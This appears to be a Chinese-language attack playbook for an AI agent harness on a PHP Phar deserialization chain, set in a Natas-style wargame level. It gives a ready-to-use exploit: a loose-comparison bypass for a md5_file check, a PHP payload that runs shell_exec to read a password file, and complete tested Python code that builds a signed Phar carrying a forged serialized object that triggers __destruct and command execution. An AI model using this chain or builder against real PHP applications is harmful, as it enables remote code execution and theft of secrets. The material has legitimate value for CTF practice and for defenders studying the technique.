---
source: "harness 自建（PHP 反序列化 / Phar 免 unserialize 触发链；含「沙箱没有 php 时用 Python 手写 Phar」的实测配方，训练指引阶段一主题）"
version: "1.2"
category: web
---

# PHP：反序列化触发链（Phar 免 unserialize 也能触发）+ 没有 php 怎么造 Phar

检索词：php 反序列化 unserialize phar 元数据 __destruct 触发 md5_file phar:// 松散比较 python 造 phar 签名 0x10000


## 识别

源码里有**对象被反序列化**的痕迹：`unserialize($data)`、`__destruct()` / `__wakeup()` /
`__toString()` 里有危险动作（`system()`、`passthru()`、`exec()`…），
并且有个**校验**挡在前面（例如 `md5_file($f) == $sig`）。

典型形态（上传器 + 析构里执行）：

```php
class Executor{
    private $filename="";
    private $signature='adeafbadbabec0dedabada55ba55d00d';
    function __construct(){ $this->filename=$_POST["filename"]; /* 保存上传文件 */ }
    function __destruct(){
        chdir("/某目录/upload/");
        if(md5_file($this->filename) == $this->signature){   // ← 校验
            passthru("php " . $this->filename);               // ← 执行
        }
    }
}
```

## 一、校验怎么绕

- **`==` 松散比较**：`"任意非空字符串" == true` 为真。
  所以只要能让**被比较的那一侧是布尔 true**，校验就恒成立——
  这就要「把对象本身控制住」（见下）。
- 目标里的 `$signature` 是**类的默认属性值**；反序列化出来的对象可以把它换成 `true`。

## 二、触发不一定靠 `unserialize()`

**Phar 的元数据在「访问」时就会被反序列化**——不经过 `unserialize()`：

- 任何接受**文件路径**的函数，只要路径以 `phar://` 开头，Phar 就会打开这个归档，
  并且**把归档里的元数据 unserialize 一遍**；
- 典型入口：`md5_file()`、`file_exists()`、`filemtime()`、`filesize()`、
  `is_file()`、`copy()`、`getimagesize()`、`fopen()`、`include`…
- 于是「校验函数只接受路径」正好是入口：`md5_file("phar://…")` → 触发元数据反序列化 →
  触发 `__destruct` → 用**我们放进元数据里的那个对象**（signature=true、filename=载荷）去执行。

## 三、整体步骤

1. **先传载荷**：一个 PHP 文件（例如 `pwn.php`，内容 `<?php echo shell_exec('cat /etc/natas_webpass/natasN'); ?>`），
   传到目标的上传目录（文件名按目标的要求给）。
2. **再造一个 Phar**：元数据里放一个**和目标同名同属性**的对象，
   `signature` 设成 `true`、`filename` 设成第 1 步那个载荷的文件名。
3. **再把 Phar 传上去**（和载荷同一个目录）。
4. **触发**：让目标去 `md5_file("phar://那个Phar/里面的文件名")`
   ——通常就是「文件名参数」填 `phar://test.phar/test.txt`。
   注意目标代码里常有 `chdir(上传目录)`，所以 `phar://` 后面用**相对路径**。
5. **交付物是下一关的登录口令**（不是回显本身）。

## 四、没有 php 怎么造 Phar（用 Python，实测可用）

沙箱里常常没有 php（先 `sandbox.probe` 确认），就**按容器格式手写**。
Phar = `stub` + `manifest` + `文件内容` + `签名`，整数一律小端。

```python
import hashlib, struct, time, zlib

def php_serialize_private(cls, props):
    """PHP serialize() 格式：私有属性名是 \\0类名\\0属性名。"""
    out = b'O:%d:"%s":%d:{' % (len(cls), cls.encode(), len(props))
    for name, value in props:
        key = ("\0%s\0%s" % (cls, name)).encode()
        if value is True:
            val = b'b:1;'
        elif value is False:
            val = b'b:0;'
        else:
            val = b's:%d:"%s";' % (len(value.encode()), value.encode())
        out += b's:%d:"%s";%s' % (len(key), key, val)
    return out + b'}'

def build_phar(meta, fname="x", content=b"x"):
    stub = b"<?php __HALT_COMPILER(); ?>\r\n"
    # 单个文件条目
    entry  = struct.pack("<I", len(fname)) + fname.encode()
    entry += struct.pack("<I", len(content))          # 未压缩大小
    entry += struct.pack("<I", int(time.time()))      # 时间戳
    entry += struct.pack("<I", len(content))          # 压缩后大小（不压缩=一样）
    entry += struct.pack("<I", zlib.crc32(content) & 0xffffffff)
    entry += struct.pack("<I", 0)                     # 该文件的 flags
    entry += struct.pack("<I", 0)                     # 该文件的元数据长度
    # manifest：长度只算到「文件条目」为止，不含文件内容
    manifest_len = 18 + len(meta) + len(entry)
    head  = struct.pack("<I", 1)                      # 文件数
    head += bytes([0x11, 0x00])                        # API 版本字节（没有目录条目时用这个）
    head += struct.pack("<I", 0x00010000)             # ★全局 flags：必须带 PHAR_HDR_SIGNATURE
    head += struct.pack("<I", 0)                      # alias 长度（没有 alias 就是 0）
    body  = stub + struct.pack("<I", manifest_len) + head
    body += struct.pack("<I", len(meta)) + meta + entry
    data  = body + content
    digest = hashlib.md5(data).digest()               # 16 字节原始 md5
    # 签名块顺序固定：摘要 | flags(1=MD5) | "GBMB"（flags 紧挨在 GBMB 前面）
    phar = data + digest + struct.pack("<I", 1) + b"GBMB"
    assert phar[-4:] == b"GBMB" and phar[-8:-4] == struct.pack("<I", 1)   # 自检：顺序别写反
    return phar
```

用法：

```python
meta = php_serialize_private("Executor", [("filename", "pwn.php"),
                                           ("signature", True),
                                           ("init", False)])
open("test.phar", "wb").write(build_phar(meta))
```

## 五、容易踩的点（每一条都实测过）

- ★ **全局 flags 必须带 `0x00010000`（PHAR_HDR_SIGNATURE）**：
  不带的话 PHP 打开归档时直接报 **"does not have a signature"**（`md5_file()` 失败），
  触发链就断了——这是最容易漏的一处。
- **API 版本字节是 `0x11 0x00`**（1.1.0，没有目录条目时用这个），
  不是 `0x10 0x01`；版本低于 1.0.0 会被拒绝。
- **manifest 长度只算到文件条目为止**（不含文件内容），算错了 PHP 会读歪。
- **签名块在文件末尾**：`[摘要][4 字节 flags][GBMB]`；
  MD5 摘要 16 字节（flags=1）、SHA1 摘要 20 字节（flags=2）；
  **摘要覆盖的是「整个文件去掉签名块」**（含 stub），不是只有 manifest。
- 目标报错是可见的（`Warning: md5_file(phar://…): failed to open stream: …`），
  照着报错改格式最快。
- `phar.readonly` 只影响**用 php 造 Phar**；用 Python 手写不受它限制。
- stub 里必须有 `__HALT_COMPILER();`，否则 PHP 不认这个归档。
- 元数据里的**类名、属性名、属性顺序**要和目标源码里的**完全一致**（私有属性名带 `\0`）。
- 载荷文件要**先**传上去；目标里 `chdir()` 到上传目录后，`phar://` 用相对路径。
